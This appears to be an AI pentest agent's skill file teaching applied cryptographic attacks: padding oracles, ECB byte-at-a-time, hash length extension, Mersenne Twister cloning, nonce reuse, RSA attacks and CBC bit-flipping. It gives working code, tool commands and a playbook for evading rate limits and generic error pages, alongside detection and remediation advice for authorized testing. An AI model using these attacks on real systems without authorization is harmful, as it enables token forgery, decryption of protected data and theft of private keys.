---
name: godmode-crypto-attacks
description: "Applied cryptographic attacks for authorized pentest, CTF, and crypto research: CBC padding oracle (decrypt + encrypt/forge), ECB cut-and-paste and byte-at-a-time ECB decryption, hash length extension (MD5/SHA-1/SHA-2 Merkle-Damgard MACs), weak/predictable PRNG (Mersenne Twister cloning, time-seeded, LCG), nonce/IV reuse (AES-CTR keystream reuse, GCM forbidden-attack/authentication-key recovery, ECDSA k-reuse), RSA attacks (small-e / low public exponent, common modulus, Hastad broadcast, Franklin-Reiter, Wiener small-d, Bleichenbacher/Marvin PKCS#1v1.5 oracle), CBC bit-flipping for auth/ACL bypass, and JWT alg-confusion crypto overlap. Load when a token, cookie, session blob, licence, or API uses a block cipher, MAC, RSA, or custom crypto you can tamper with or time."
version: "1.2.0"
last_verified: "2026-12-25"
category: crypto
surface: "Application cryptography (tokens, cookies, APIs, custom protocols)"
severity: critical
difficulty: advanced
triggers:
  - "padding oracle"
  - "cbc bit flipping"
  - "ecb cut and paste"
  - "hash length extension"
  - "nonce reuse"
  - "gcm nonce reuse"
  - "rsa attack"
  - "bleichenbacher"
  - "marvin attack"
  - "ecdsa nonce reuse"
  - "predictable prng"
  - "weak random token"
  - "crypto oracle"
tags:
  - crypto
  - padding-oracle
  - rsa
  - aes
  - prng
  - side-channel
mitre:
  - T1557
  - T1600
cwe:
  - CWE-327
  - CWE-328
  - CWE-330
  - CWE-347
  - CWE-323
  - CWE-780
  - CWE-208
capec:
  - CAPEC-463
  - CAPEC-97
  - CAPEC-461
tools:
  - python3
  - pycryptodome
  - sympy
  - sage
  - hashpump
  - rsactftool
  - padbuster
  - hashcat
  - john
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-jwt
  - godmode-tls-attacks
authorization: required
sources:
  - title: "Cryptopals Crypto Challenges (sets 1-8)"
    url: "https://cryptopals.com/"
    kind: research
  - title: "PortSwigger Web Security Academy — concepts (padding oracle / crypto)"
    url: "https://portswigger.net/kb/issues/00400900_padding-oracle"
    kind: docs
  - title: "The Marvin Attack (RSA PKCS#1 v1.5 timing oracle) — Hubert Kario / Red Hat"
    url: "https://people.redhat.com/~hkario/marvin/"
    date: "2023-09"
    kind: research
  - title: "IACR ePrint 2023/1442 — Everlasting ROBOT / Marvin timing analysis"
    url: "https://eprint.iacr.org/2023/1442.pdf"
    date: "2023"
    kind: research
  - title: "CVE-2024-2408 — PHP openssl_private_decrypt PKCS#1 v1.5 Marvin timing side-channel (GHSA-hh26-4ppw-5864)"
    url: "https://github.com/php/php-src/security/advisories/GHSA-hh26-4ppw-5864"
    date: "2024-06"
    kind: cve
  - title: "openwall php_mt_seed — PHP mt_rand() seed cracker"
    url: "https://github.com/openwall/php_mt_seed"
    kind: tool
  - title: "CVE-2025-0306 — Ruby OpenSSL RSA PKCS#1 v1.5 Marvin timing side-channel (CWE-385)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-0306"
    date: "2025-01"
    kind: cve
  - title: "ASIACRYPT 2024 / IACR ePrint 2024/296 — Gao & Wang, lattice sieving for ECDSA partial-nonce (sub-1-bit leakage) key recovery"
    url: "https://eprint.iacr.org/2024/296"
    date: "2024"
    kind: research
  - title: "Buchanan, Gilchrist, Finlow-Bates — ECDSA Cracking Methods (survey)"
    url: "https://arxiv.org/abs/2504.07265"
    date: "2025-04"
    kind: research
  - title: "Breitner & Heninger — Biased Nonce Sense: lattice attacks against weak ECDSA nonces in the wild (Bitcoin/TLS/SSH)"
    url: "https://eprint.iacr.org/2019/023.pdf"
    date: "2019"
    kind: research
  - title: "hashcat — hash-mode reference (JWT 16500, bcrypt, NetNTLM, etc.)"
    url: "https://hashcat.net/wiki/doku.php?id=example_hashes"
    kind: tool
  - title: "Nonce-Disrespecting Adversaries — practical GCM nonce-reuse (Bock/Zauner/Devlin)"
    url: "https://github.com/nonce-disrespect/nonce-disrespect"
    date: "2016"
    kind: research
  - title: "HackTricks — Cryptographic/Compression Algorithms & Attacks"
    url: "https://book.hacktricks.wiki/en/crypto-and-stego/index.html"
    kind: research
  - title: "RsaCtfTool — RSA attack automation"
    url: "https://github.com/RsaCtfTool/RsaCtfTool"
    kind: tool
---

# Applied Cryptographic Attacks — Offensive Methodology

Crypto almost never fails because AES is broken; it fails at the seams — the mode of operation, the IV/nonce handling, the MAC construction, the padding check, the random source, the RSA padding. When an application hands you a token, cookie, licence, or ciphertext you can resubmit (an *oracle*) or merely *time*, you can frequently decrypt, forge, or recover keys without touching the primitive itself. This skill is the decision tree for recognising which weakness you are looking at and turning it into impact.

> **Authorization:** Only attack crypto on systems within a written, authorized scope, your own lab, or a CTF. Oracle attacks send thousands of requests and key recovery is high-impact — gate production targets and confirm rules of engagement first. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Classify the blob.** Length, encoding (base64/hex/base64url), and structure. Is the length a multiple of 8 or 16 (block cipher)? Fixed 16/32/64 bytes (hash/MAC/GCM tag)? ~Modulus-sized big integer (RSA)?
2. **Find the oracle.** Does the server *decrypt* your input and tell you (directly or via error/timing) whether padding/MAC/parse succeeded? Does it *encrypt* attacker-controlled data and return it? Either direction is exploitable.
3. **Map controllable vs. fixed bytes.** Flip one byte of ciphertext and observe: error changes = you have a distinguisher; plaintext echoed = you have a plaintext-recovery/forgery surface.
4. **Pick the attack** from the sections below based on primitive + mode + oracle direction.
5. **Prove impact safely** — decrypt/forge a *benign* token, escalate one privilege field, or recover a *test* key. Avoid dumping real secrets.

---

## Reconnaissance & Primitive Fingerprinting

```python
# Classify an opaque token quickly
import base64, binascii
def classify(tok):
    for name, dec in [("b64url", lambda s: base64.urlsafe_b64decode(s+"="*(-len(s)%4))),
                      ("b64",    lambda s: base64.b64decode(s+"="*(-len(s)%4))),
                      ("hex",    binascii.unhexlify)]:
        try:
            raw = dec(tok); break
        except Exception:
            raw = None
    n = len(raw) if raw else 0
    print(f"{name=} bytes={n} mod16={n%16} mod8={n%8}")
    # 16/32/48/64 and splits cleanly -> likely CBC/ECB block cipher
    # 16-byte trailer after a block multiple -> possibly GCM tag or CBC-MAC
```

Decision hints:
- **Length % 16 == 0 and changes by 16 bytes per added char** → CBC or ECB (AES). Identical plaintext blocks producing identical ciphertext blocks → **ECB**.
- **Ciphertext length == plaintext length (+fixed tag)** → stream mode (CTR/GCM/ChaCha). Watch for IV/nonce reuse.
- **~256/384/512-byte big integer** → RSA (2048/3072/4096). Tiny ciphertext for a big modulus → small message / small `e`.
- **Hex MAC appended to a message** → likely `H(secret || message)` (length-extension candidate) vs HMAC (not extendable).

---

## Padding Oracle (CBC) — decrypt and forge without the key

A padding oracle exists when the server decrypts attacker CBC ciphertext and its behaviour differs between *valid* and *invalid* PKCS#7 padding (distinct error, status code, timing, or response length). CBC's `P_i = D_k(C_i) XOR C_{i-1}` means controlling `C_{i-1}` lets you control the plaintext after decryption — the oracle leaks `D_k(C_i)` one byte at a time.

### Decryption (recover plaintext)

```python
# Minimal CBC padding-oracle decryption of one block.
# oracle(iv, ct_block) -> True if padding valid.
def decrypt_block(C_prev, C, oracle, bs=16):
    I = bytearray(bs)        # intermediate state D_k(C)
    P = bytearray(bs)
    forged = bytearray(bs)
    for pad in range(1, bs+1):
        idx = bs - pad
        for k in range(idx+1, bs):     # set already-known tail to current pad value
            forged[k] = I[k] ^ pad
        for guess in range(256):
            forged[idx] = guess
            if oracle(bytes(forged), C):
                # guard against the natural-padding false positive on the last byte
                if pad == 1:
                    forged[idx-1] ^= 1
                    if not oracle(bytes(forged), C):
                        forged[idx-1] ^= 1; continue
                    forged[idx-1] ^= 1
                I[idx] = guess ^ pad
                P[idx] = I[idx] ^ C_prev[idx]   # real plaintext
                break
    return bytes(P), bytes(I)
```

### Encryption (forge a chosen plaintext)

Once you can recover `I = D_k(C)` for any block, you can **manufacture a ciphertext that decrypts to a plaintext you choose** — no key needed. Pick the last ciphertext block arbitrarily, compute its `I`, set `C_{prev} = I XOR desired_plaintext`, and chain backwards. This is how padding oracles become *privilege-forgery*, not just disclosure.

Tooling: `padbuster <url> <ciphertext> <blocksize> -encoding 0 -cookies ...`. Write a custom oracle when the signal is timing/length rather than an error string.

---

## ECB attacks — cut-and-paste and byte-at-a-time decryption

ECB encrypts each block independently: identical plaintext blocks → identical ciphertext blocks, and blocks are rearrangeable.

- **Cut-and-paste:** if the app encrypts structured data (`user=attacker&role=user`) under ECB and you control block-aligned input, splice a `role=admin` block you crafted via a separate controlled input into the token. Align fields to 16-byte boundaries, then swap blocks.
- **Byte-at-a-time decryption** of an unknown appended secret (`AES-ECB(attacker || SECRET)`):

```python
# Recover SECRET one byte at a time when you prefix controlled bytes.
def ecb_byte_at_a_time(encrypt, bs=16):
    secret_len = detect_len(encrypt, bs)     # watch for ciphertext length jump
    known = b""
    for i in range(secret_len):
        pad = b"A" * (bs - 1 - (len(known) % bs))
        block = (len(pad) + len(known)) // bs
        target = encrypt(pad)[block*bs:(block+1)*bs]
        for g in range(256):
            trial = encrypt(pad + known + bytes([g]))[block*bs:(block+1)*bs]
            if trial == target:
                known += bytes([g]); break
    return known
```

Detect ECB in the wild: feed ≥ 3 blocks of identical bytes and look for repeating 16-byte ciphertext chunks.

---

## Hash length extension

Applies to MACs built as `tag = H(secret || message)` with a **Merkle-Damgard** hash (MD5, SHA-1, SHA-256, SHA-512). Knowing `tag` and `len(secret||message)` (brute-force the secret length), you can compute a valid tag for `message || glue_padding || attacker_suffix` **without the secret** — because the hash state after the known message is exactly `tag`.

```bash
# hashpump / hash_extender
hashpump -s <known_tag> -d "user=guest" -a "&admin=true" -k <guessed_secret_len>
# -> new message (with \x80...glue padding) and a new valid tag
hash_extender --data "user=guest" --secret 16 --append "&admin=true" \
              --signature <tag> --format sha256
```

Impact: forge authenticated parameters / extend signed command strings. **HMAC is immune** (nested construction) — length extension only hits the naive `H(secret||msg)` pattern.

---

## Weak / predictable PRNG

Security tokens, password-reset tokens, and session IDs from a non-CSPRNG are recoverable.

- **Mersenne Twister (Python `random`, PHP `mt_rand`, Java `Random` is an LCG):** MT19937 is fully reconstructable from **624 consecutive, untruncated 32-bit outputs** by inverting the tempering function; you then clone the generator and predict all future outputs (earlier outputs need an extra untwist step). Truncated outputs (PHP `mt_rand()` returns the top 31 bits; `random.random()` uses 53 bits from two outputs; `randint` ranges) need more samples and a solver (z3) or a tool such as `php_mt_seed` for seed recovery.
- **Time-seeded:** if seeded with `time()`/PID, brute-force the seed over a small window and regenerate the token offline.
- **LCG (`java.util.Random`, glibc `rand()`):** recover state from a couple of outputs; lattice/algebra recovers the seed.

```python
# Clone MT19937 from 624 observed outputs, then predict the next token
def _undo_rshift(y, s):            # inverts y ^= y >> s
    x = y
    for _ in range(32 // s + 1):
        x = y ^ (x >> s)
    return x & 0xFFFFFFFF
def _undo_lshift(y, s, mask):      # inverts y ^= (y << s) & mask
    x = y
    for _ in range(32 // s + 1):
        x = y ^ ((x << s) & mask)
    return x & 0xFFFFFFFF
def untemper(y):                   # undo MT19937 tempering, last step first
    y = _undo_rshift(y, 18)
    y = _undo_lshift(y, 15, 0xEFC60000)
    y = _undo_lshift(y, 7, 0x9D2C5680)
    return _undo_rshift(y, 11)
# observed_624 = 624 consecutive, untruncated 32-bit outputs (e.g. Python getrandbits(32))
state = [untemper(o) for o in observed_624]
import random; r = random.Random(); r.setstate((3, tuple(state)+(624,), None))
next_token = r.getrandbits(32)   # equals the target's next getrandbits(32)
# Tested: temper/untemper round-trip on 100,000 random values, and a clone that predicts the next
#   10,000 outputs of a live random.Random instance.
```

---

## Nonce / IV reuse

- **AES-CTR / ChaCha keystream reuse:** two messages under the same key+nonce give `C1 XOR C2 = P1 XOR P2`. With crib-dragging (or one known plaintext) you recover both. Any protocol that reuses a counter/nonce leaks plaintext.
- **AES-GCM nonce reuse ("forbidden attack"):** reusing a (key, nonce) pair across two messages lets an attacker **recover the GHASH authentication key `H`** by solving a polynomial over GF(2^128) from the two (ciphertext, tag) pairs — after which you can **forge tags for arbitrary ciphertexts** under that nonce. Joux's attack; see *Nonce-Disrespecting Adversaries* for internet-scale findings and PoC.
- **ECDSA / (EC)DSA `k` reuse:** signing two messages with the same nonce `k` recovers the private key directly: `k = (z1 - z2)/(s1 - s2)`, then `d = (s1·k - z1)/r`. Also exploitable with *biased*/partially-known `k` via lattice (LLL/HNP) — see `godmode-tls-attacks` crossref for TLS signing.

```python
# ECDSA private key from two signatures sharing k (same r)
def recover_ecdsa_d(r, s1, z1, s2, z2, n):
    k = ((z1 - z2) * pow(s1 - s2, -1, n)) % n
    d = ((s1 * k - z1) * pow(r, -1, n)) % n
    return d
```

---

## RSA attacks

| Condition | Attack | How |
|---|---|---|
| `e=3`, `m^e < N` (no padding) | **Small-e / cube root** | `m = iroot(c, e)` — plaintext never wrapped the modulus |
| Same `m`, `e` recipients ≥ `e`, different `N` | **Hastad broadcast** | CRT to get `m^e mod ΠN`, then exact `e`-th root |
| Same `N`, two `e` with `gcd(e1,e2)=1` | **Common modulus** | `m = c1^a · c2^b mod N` where `a·e1 + b·e2 = 1` (ext-gcd) |
| `d < N^0.292` (small private exponent) | **Wiener / Boneh-Durfee** | continued fractions of `e/N` recover `d` |
| Related messages `m` and `m+r` with small `e` | **Franklin-Reiter** | GCD of two polynomials mod `N` |
| PKCS#1 v1.5 decryption oracle (error/timing) | **Bleichenbacher / ROBOT / Marvin** | adaptive-chosen-ciphertext; narrow the interval containing `m` |

```python
# Common modulus
from math import gcd
def common_modulus(c1, c2, e1, e2, N):
    def egcd(a,b):
        if b==0: return a,1,0
        g,x,y = egcd(b,a%b); return g,y,x-(a//b)*y
    g,a,b = egcd(e1,e2)
    if a<0: c1 = pow(c1,-1,N); a=-a
    if b<0: c2 = pow(c2,-1,N); b=-b
    return (pow(c1,a,N) * pow(c2,b,N)) % N
```

**Bleichenbacher / Marvin (modern):** a server that behaves differently (error, TLS alert, or merely *response time*) on valid vs invalid PKCS#1 v1.5 padding is a decryption oracle. The 2023 **Marvin attack** showed the oracle is frequently a *timing* side channel across major libraries — treat any RSA-PKCS#1v1.5 decryption endpoint as suspect and measure timing distributions, not just error strings. Automate RSA recovery with **RsaCtfTool** (`rsactftool --publickey key.pub --uncipher c`).

---

## CBC bit-flipping (integrity-free CBC)

If a CBC-encrypted blob is *not* authenticated (no MAC/AEAD), flipping bit `j` in ciphertext block `C_{i-1}` flips the same bit in plaintext block `P_i` (while corrupting `P_{i-1}` to garbage). Use it to toggle `admin=0`→`admin=1` or `role=user`→`role=root` when you can spare one garbled block (push it into a block you don't care about).

```python
# Flip plaintext at absolute offset to a target value (previous block gets corrupted)
def bitflip(ct, offset, cur_byte, want_byte, bs=16):
    ct = bytearray(ct)
    ct[offset - bs] ^= cur_byte ^ want_byte   # XOR delta into prior block
    return bytes(ct)
```

---

## JWT crypto overlap

`alg:none`, HS/RS confusion (sign with RSA *public* key as the HMAC secret), weak HMAC secret cracking, and `kid`/`jku`/`x5u` abuse are JWT-specific — covered fully in `godmode-jwt`. The crypto primitives (RSA signature misuse, HMAC) are the same ones above; cross-load that skill when the blob is a JWT.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2023-09 | **Marvin Attack** — RSA PKCS#1 v1.5 decryption is a *timing* oracle (Bleichenbacher class) measurable over the network | Any RSAES-PKCS1-v1_5 decryption endpoint | Kario/Red Hat; move to OAEP — people.redhat.com/~hkario/marvin |
| 2024 | **CVE-2024-2408** PHP `openssl_private_decrypt` (needs OpenSSL with implicit rejection, 3.2+ or backport), **CVE-2024-30171** BouncyCastle (<1.78), **CVE-2023-46809** Node.js | RSA PKCS#1v1.5 impls | Marvin family; verify affected versions in each advisory before citing |
| 2025-01 | **CVE-2025-0306** — Ruby's OpenSSL binding is a Marvin-class RSA timing oracle (CWE-385 covert timing channel) | Ruby apps doing RSA PKCS#1v1.5 decrypt | NVD 2025-01-09; fix = stop using PKCS#1v1.5 (OAEP). Red Hat tracks Marvin across langs/libs incl. an Oracle Java CPU entry — confirm each ID in its advisory |
| 2024 | **Lattice-sieving nonce recovery** — ECDSA key recovery from *sub-1-bit* average nonce leakage on short curves | Any (EC)DSA leaking even fractional nonce bits (cache/branch/timing) | Gao & Wang, ASIACRYPT 2024 / ePrint 2024/296 — pushes HNP/LLL far past the old ~2-bit threshold |
| 2024-25 | **In-the-wild ECDSA nonce reuse** across six cryptocurrencies, incl. cross-chain `k` reuse; honeypot-confirmed active theft | Wallets/signers with broken `k` generation | Univ. Liège study (first confirmation attackers actively exploit it); contrast RFC 6979 deterministic nonces as the fix |
| ongoing | **GCM nonce-reuse "forbidden attack"** recovering `H` → tag forgery | Any AES-GCM with a repeated (key,nonce) | Nonce-Disrespecting Adversaries PoC |
| ongoing | **ECDSA biased/partial-nonce** key recovery via lattice (HNP/LLL) | Weak `k` generation, leaked nonce bits | pair with timing/EM leaks; see ECDSA Cracking Methods survey (arXiv 2025) |

Always verify a CVE number and affected versions against the vendor advisory — never cite from memory.

---

## Technique Arsenal

The sections above carry the high-signal path. The **full, copy-paste arsenal** — per-primitive working PoCs and tool recipes (padding-oracle decrypt+forge, byte-at-a-time ECB, length-extension command lines, MT19937/LCG/glibc-rand cloners, CTR crib-drag, GCM forbidden-attack `H` recovery, ECDSA k-reuse and lattice/HNP recovery, the RSA attack matrix with `RsaCtfTool` flag mapping, and hash/JWT cracking with `hashcat`/`john`) — is in [`arsenal.md`](arsenal.md) in this skill folder. Load it when you need the exhaustive set for a specific primitive.

Fast tool reflexes:

```bash
# RSA swiss-army: tries factordb/Fermat/Wiener/Boneh-Durfee/Hastad/common-modulus/small-e/partial-key
RsaCtfTool --publickey pub.pem --uncipher cipher.bin
RsaCtfTool --publickey pub.pem --private --attack wiener,boneh_durfee,hastads
# JWT HS256 weak-secret crack (alg-confusion/weak-key crossover with godmode-jwt)
hashcat -a 0 -m 16500 jwt.txt wordlist.txt      # mode 16500 = JWT (HMAC)
john jwt.txt --format=HMAC-SHA256 --wordlist=wordlist.txt
# Extracted DB hashes -> hashcat modes: MySQL4.1 -m 300, MSSQL2012 -m 1731, Postgres md5 -m 12, bcrypt -m 3200
# CBC padding oracle (error OR timing/length signal)
padbuster <url> <ct_b64> 16 -encoding 0 -cookies "sess=<ct_b64>"
```

## Bypass Playbook

Crypto "bypasses" are about defeating the countermeasures that are supposed to close an oracle: constant-time comparison, generic error pages, rate limits, and padding-check hardening. Each is tied to what it defeats and what it leaves observable. The **full playbook** — timing-oracle statistical extraction (box-test, repeated sampling, network-jitter filtering), distinguishing `MAC-then-pad` vs `pad-then-MAC` failure signals, collapsing a merged error page into an oracle via length/timing deltas, Bleichenbacher/Marvin interval-narrowing acceleration, and tcache-style request minimisation — is in [`bypasses.md`](bypasses.md).

```text
Defeat generic error page     -> switch the distinguisher to response LENGTH or TIMING, not the error string
Defeat constant-time MAC check -> target the PADDING check (CBC) / the PARSE step (PKCS#1) which often isn't constant-time
Defeat rate-limit on oracle    -> batch/parallelise, prioritise high-information guesses, resume from partial state
Defeat "we use AES so we're safe" -> attack the MODE/IV/nonce/MAC seam, never the primitive
```

---

## Proving Impact (Safe PoC)

- Decrypt or forge a **benign, non-production** token (e.g. flip `role=guest`→`role=tester` on your own account) and screenshot the privilege change.
- For RSA/ECDSA key recovery, recover a **test** key you planted, or demonstrate recovery against a staging key with the client's sign-off — do not exfiltrate production private keys.
- For padding oracles, recover a single short, non-sensitive known value to prove the oracle, then stop.

---

## Detection / Defender View

- **Padding/Bleichenbacher oracles:** bursts of thousands of near-identical decrypt requests with tiny ciphertext mutations; elevated rate of "decryption/padding failed" events; for timing oracles, look for a client taking precise repeated measurements.
- **ECB:** not log-visible, but code review and traffic inspection reveal repeating 16-byte blocks.
- **Nonce reuse:** monitor for repeated IV/nonce values in protocol logs; GCM/CTR nonces must never repeat per key.
- **PRNG abuse:** hard to see; detect via unusually successful token guessing / session fixation attempts.
- **Hunt:** WAF/app rules on high-volume submissions of malformed ciphertext to a single decrypt endpoint; alert on repeated RSA decryption failures.

## Remediation

- **Use authenticated encryption (AEAD):** AES-GCM or ChaCha20-Poly1305 with a **unique nonce per message** (random 96-bit or a strict counter). Never deploy raw CBC/CTR without a MAC; prefer encrypt-then-MAC if you must.
- **Kill padding oracles:** constant-time padding+MAC verification, identical error/timing for all failures; better, switch to AEAD.
- **RSA:** use **OAEP** for encryption and **PSS** for signatures; retire PKCS#1 v1.5 decryption (Marvin). Enforce constant-time implementations.
- **MACs:** use **HMAC** (immune to length extension), never `H(secret||msg)`.
- **Randomness:** generate all tokens/keys/nonces from a CSPRNG (`secrets`, `/dev/urandom`, `getrandom(2)`), never `rand()`/`mt_rand()`/`java.util.Random`.
- **ECDSA:** use deterministic nonces (RFC 6979) or Ed25519 to eliminate `k`-reuse/bias.

## Engagement Cheatsheet

```bash
# 1. classify blob: length %16/%8, big-int size, encoding
# 2. CBC padding oracle (plaintext + forge)
padbuster <url> <ct> 16 -encoding 0 -cookies "sess=<ct>"
# 3. ECB detection + byte-at-a-time (custom script)
# 4. hash length extension
hashpump -s <tag> -d "user=guest" -a "&admin=1" -k <secretlen>
# 5. RSA swiss-army
rsactftool --publickey pub.pem --uncipher cipher.bin
# 6. ECDSA k-reuse / nonce bias -> recover d (custom + sage/LLL)
# 7. PRNG: collect 624 MT outputs -> untemper -> clone -> predict
```

## Pitfalls & OPSEC

- Padding-oracle false positive: the **last byte** guess can hit natural `\x01` padding — always perturb the penultimate byte to confirm.
- HMAC is **not** length-extendable; confirm the construction before spending time on hashpump.
- GCM forbidden-attack needs genuine nonce *reuse under the same key* — a fresh random nonce each time defeats it.
- Timing oracles need many samples and low jitter; run from close to the target and use statistical tests (not single measurements).
- Oracle attacks are *loud* (thousands of requests) — throttle to RoE and expect WAF/rate-limit interference.

## Key References

- CWE-327 (broken crypto), CWE-328 (weak hash), CWE-330 (insufficient randomness), CWE-347 (improper signature verification), CWE-323 (nonce reuse), CWE-780 (RSA w/o OAEP), CWE-208 (timing side channel); CAPEC-463/97/461; ATT&CK T1557/T1600.
- Cryptopals — https://cryptopals.com/ (CBC/ECB/MT19937/RSA/GCM challenge sets)
- php_mt_seed (PHP mt_rand seed recovery) — https://github.com/openwall/php_mt_seed
- CVE-2024-2408 PHP advisory — https://github.com/php/php-src/security/advisories/GHSA-hh26-4ppw-5864
- Marvin Attack — https://people.redhat.com/~hkario/marvin/ and IACR ePrint 2023/1442 — https://eprint.iacr.org/2023/1442.pdf ; CVE-2025-0306 (Ruby) — https://nvd.nist.gov/vuln/detail/CVE-2025-0306
- Nonce-Disrespecting Adversaries (GCM) — https://github.com/nonce-disrespect/nonce-disrespect
- ECDSA nonce lattice: Biased Nonce Sense (2019) — https://eprint.iacr.org/2019/023.pdf ; Gao & Wang ASIACRYPT 2024 — https://eprint.iacr.org/2024/296 ; ECDSA Cracking Methods (2025) — https://arxiv.org/abs/2504.07265
- HackTricks Crypto — https://book.hacktricks.wiki/en/crypto-and-stego/index.html
- RsaCtfTool — https://github.com/RsaCtfTool/RsaCtfTool ; hashcat hash-mode reference — https://hashcat.net/wiki/doku.php?id=example_hashes
- Companion files: [`arsenal.md`](arsenal.md) (full PoCs + tool recipes), [`bypasses.md`](bypasses.md) (oracle/countermeasure bypass playbook)
